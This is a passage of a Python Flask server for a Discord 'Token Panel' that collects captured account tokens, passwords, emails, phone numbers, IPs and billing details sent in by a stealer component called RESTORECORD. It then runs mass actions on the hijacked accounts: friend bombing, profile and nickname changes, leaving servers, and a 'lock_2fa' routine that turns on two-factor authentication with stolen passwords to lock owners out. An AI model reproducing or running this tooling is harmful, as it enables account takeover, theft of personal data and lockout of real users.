        return jsonify({'ok': True, 'message': f'Friend bombing with {len(valid)} tokens'})

    elif action == 'status_changer':
        text = data.get('text', '').strip()
        status_type = data.get('type', 'online')
        if status_type not in ('online', 'idle', 'dnd', 'invisible'):
            status_type = 'online'
        valid = tkns.get('valid', [])

        def _status_one(tok, txt, stype):
            payload = {'status': stype, 'custom_status': {'text': txt} if txt else None}
            _discord_patch(tok, '/users/@me/settings', payload)
            time.sleep(0.5)

        _run_action_bg(identifier, 'status_changer', _status_one, valid, text, status_type)
        return jsonify({'ok': True, 'message': f'Changing status on {len(valid)} tokens'})

    elif action == 'nick_changer':
        guild_id = data.get('guild_id', '').strip()
        nickname = data.get('nickname', '').strip()
        if not guild_id or not nickname:
            return jsonify({'error': 'Guild ID and nickname required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        in_guild = []
        skipped_count = 0
        for t in valid:
            tok = t.get('token', '')
            if tok and _check_guild_membership(tok, guild_id):
                in_guild.append(t)
            else:
                skipped_count += 1
        if not in_guild:
            return jsonify({'ok': True, 'message': f'No tokens in guild (skipped {skipped_count})'})

        def _nick_one(tok, gid, nick):
            _discord_patch(tok, f'/guilds/{gid}/members/@me', {'nick': nick})
            time.sleep(0.5)

        _run_action_bg(identifier, 'nick_changer', _nick_one, in_guild, guild_id, nickname)
        msg = f'Changing nicks on {len(in_guild)} tokens'
        if skipped_count:
            msg += f' — skipped {skipped_count} not in guild'
        return jsonify({'ok': True, 'message': msg})

    elif action == 'hypesquad':
        house = data.get('house', '1')
        try:
            house_id = int(house)
        except ValueError:
            house_id = 1
        if house_id not in (1, 2, 3):
            house_id = 1
        valid = tkns.get('valid', [])

        def _hype_one(tok, hid):
            _discord_post(tok, '/hypesquad/online', {'house_id': hid})
            time.sleep(0.5)

        _run_action_bg(identifier, 'hypesquad', _hype_one, valid, house_id)
        return jsonify({'ok': True, 'message': f'Changing HypeSquad on {len(valid)} tokens'})

    elif action == 'leave_guild':
        guild_id = data.get('guild_id', '').strip()
        if not guild_id:
            return jsonify({'error': 'Guild ID required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        in_guild = []
        skipped_count = 0
        for t in valid:
            tok = t.get('token', '')
            if tok and _check_guild_membership(tok, guild_id):
                in_guild.append(t)
            else:
                skipped_count += 1
        if not in_guild:
            return jsonify({'ok': True, 'message': f'No tokens in guild (skipped {skipped_count})'})

        def _leave_one(tok, gid):
            _discord_delete(tok, f'/users/@me/guilds/{gid}')
            time.sleep(0.8)

        _run_action_bg(identifier, 'leave_guild', _leave_one, in_guild, guild_id)
        msg = f'Leaving guild on {len(in_guild)} tokens'
        if skipped_count:
            msg += f' — skipped {skipped_count} not in guild'
        return jsonify({'ok': True, 'message': msg})

    elif action == 'bio_changer':
        bio = data.get('bio', '')
        valid = tkns.get('valid', [])

        def _bio_one(tok, b):
            _discord_patch(tok, '/users/@me', {'bio': b})
            time.sleep(0.5)

        _run_action_bg(identifier, 'bio_changer', _bio_one, valid, bio)
        return jsonify({'ok': True, 'message': f'Changing bio on {len(valid)} tokens'})

    elif action == 'display_name':
        name = data.get('name', '').strip()
        if not name:
            return jsonify({'error': 'Display name required'}), 400
        valid = tkns.get('valid', [])

        def _dn_one(tok, n):
            _discord_patch(tok, '/users/@me', {'global_name': n})
            time.sleep(0.5)

        _run_action_bg(identifier, 'display_name', _dn_one, valid, name)
        return jsonify({'ok': True, 'message': f'Changing display name on {len(valid)} tokens'})

    elif action == 'lock_2fa':
        valid = [t for t in tkns.get('valid', []) if t.get('password') and not t.get('mfa')]
        if not valid:
            return jsonify({'ok': True, 'message': 'No eligible tokens (need password, no existing 2FA)'})

        def _lock_one(tok_entry):
            tok = tok_entry.get('token', '')
            pw = tok_entry.get('password', '')
            if not tok or not pw:
                return
            try:
                import pyotp
                secret = pyotp.random_base32(32)
                totp = pyotp.TOTP(secret)
                code = totp.now()
                r = _discord_post(tok, '/users/@me/mfa/totp/enable', {
                    'password': pw, 'secret': secret, 'code': code
                })
                if r.status_code == 200:
                    rd = r.json()
                    new_token = rd.get('token')
                    if new_token:
                        tok_entry['token'] = new_token
                    tok_entry['mfa'] = True
                    tok_entry['totp_secret'] = secret
                    tok_entry['backup_codes'] = rd.get('backup_codes', [])
            except Exception:
                pass
            time.sleep(1.5)

        total = len(valid)
        _set_status(identifier, 'lock_2fa', 0, total, 0)

        def _lock_worker():
            done = 0
            errors = 0
            for t in valid:
                try:
                    _lock_one(t)
                except Exception:
                    errors += 1
                done += 1
                _set_status(identifier, 'lock_2fa', done, total, errors)
            _save_tokens(identifier, tkns)
            _set_status(identifier, 'lock_2fa', done, total, errors, running=False)

        _action_pool.submit(_lock_worker)
        return jsonify({'ok': True, 'message': f'Locking 2FA on {total} tokens'})

    elif action == 'status':
        st = _get_status(identifier)
        if not st:
            return jsonify({'ok': True})
        return jsonify({'ok': True, **st})

    return jsonify({'error': 'unknown action'}), 400


# ━━━━━━━━━━━━ API Endpoints (for RESTORECORD) ━━━━━━━━━━━━

@app.route('/api/<identifier>/config', methods=['GET'])
@api_key_required
def api_get_config(identifier):
    """RESTORECORD calls this to get webhook URL + message config for a given identifier (bot_key)."""
    cfg = _load_config(identifier)
    return jsonify(cfg)


@app.route('/api/<identifier>/tokens', methods=['POST'])
@api_key_required
def api_push_token(identifier):
    """RESTORECORD calls this to push a captured token to the panel."""
    data = request.get_json(force=True)
    tkns = _load_tokens(identifier)
    token_str = data.get('token', '')
    if not token_str:
        return jsonify({'error': 'no token'}), 400

    # Dedup by token string
    existing = {t.get('token') for t in tkns.get('valid', [])}
    existing.update(t.get('token') for t in tkns.get('invalid', []))
    if token_str in existing:
        return jsonify({'ok': True, 'status': 'duplicate'})

    entry = {
        'token': token_str,
        'user_id': data.get('user_id', ''),
        'username': data.get('username', ''),
        'display_name': data.get('display_name', ''),
        'email': data.get('email', ''),
        'phone': data.get('phone', ''),
        'password': data.get('password', ''),
        'ip': data.get('ip', ''),
        'avatar_url': data.get('avatar_url', ''),
        'nitro': data.get('nitro', False),
        'nitro_type': data.get('nitro_type', 0),
        'mfa': data.get('mfa', False),
        'has_billing': data.get('has_billing', False),
        'billing_type': data.get('billing_type', ''),
        'guilds_count': data.get('guilds_count', 0),
        'friend_count': data.get('friend_count', 0),
        'badges': data.get('badges', 0),
        'verified': data.get('verified', False),
        'captured_at': data.get('captured_at', datetime.now(timezone.utc).isoformat()),
    }

    is_valid = data.get('valid', True)
    if is_valid:
        tkns['valid'].append(entry)
    else:
        tkns['invalid'].append(entry)
    _save_tokens(identifier, tkns)
    return jsonify({'ok': True, 'status': 'added'})


@app.route('/api/<identifier>/tokens/<token_hash>', methods=['DELETE'])
@api_key_required
def api_delete_token(identifier, token_hash):
    """Remove a token by its hash."""
    tkns = _load_tokens(identifier)
    for lst_name in ('valid', 'invalid'):
        tkns[lst_name] = [t for t in tkns[lst_name]
                          if hashlib.sha256(t.get('token', '').encode()).hexdigest()[:16] != token_hash]
    _save_tokens(identifier, tkns)
    return jsonify({'ok': True})


# ━━━━━━━━━━━━ Main ━━━━━━━━━━━━
if __name__ == '__main__':
    # Create default accounts.json if it doesn't exist
    if not os.path.exists(ACCOUNTS_FILE):
        default_accounts = [
            {
                'username': 'admin',
                'password': 'admin',
                'identifier': '1',
            }
        ]
        _save_accounts(default_accounts)
        print(f'[panel] Created default accounts.json (admin/admin, identifier=1)')

    print(f'[panel] Starting Token Panel on port {PORT}')
    app.run(host='0.0.0.0', port=PORT, debug=False)
